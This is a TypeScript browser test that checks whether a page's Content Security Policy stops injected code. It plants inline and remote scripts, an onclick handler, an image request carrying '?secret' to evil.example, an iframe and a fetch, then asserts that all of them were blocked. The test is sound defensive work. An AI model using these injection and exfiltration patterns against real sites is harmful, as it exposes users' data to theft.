import { expect, test } from "../support/test.ts";

// The page shows text from programs and from messages. If code got in with it,
// the policy keeps it from running, and from sending anything away.
test("code that gets into the page doesn't run, and nothing leaves it", async ({ cthux }) => {
  const did = await cthux.page.evaluate(async () => {
    const w = window as unknown as { ran?: string[] };
    w.ran = [];
    const add = (tag: string, set: Record<string, string>, text = "") => {
      const el = Object.assign(document.createElement(tag), set);
      el.textContent = text;
      document.body.append(el);
    };
    add("script", {}, "window.ran.push('inline script')");
    add("script", { src: "https://evil.example/x.js" });
    document.body.insertAdjacentHTML("beforeend", `<b onclick="window.ran.push('handler')">x</b>`);
    (document.body.lastElementChild as HTMLElement).click();
    add("img", { src: "https://evil.example/?secret" });
    add("iframe", { src: "https://evil.example/" });
    const fetched = await fetch("https://evil.example/", { mode: "no-cors" }).then(() => "sent", () => "refused");
    await new Promise((r) => setTimeout(r, 300));
    return { ran: w.ran, fetched };
  });
  expect(did).toEqual({ ran: [], fetched: "refused" });
  const blocked = cthux.recorded().blocked.map((b) => b.split(" ")[0]!.replace(/-(elem|attr)$/, ""));
  expect(new Set(blocked)).toEqual(new Set(["script-src", "img-src", "frame-src", "connect-src"]));
  cthux.recorded().blocked.length = 0;
});
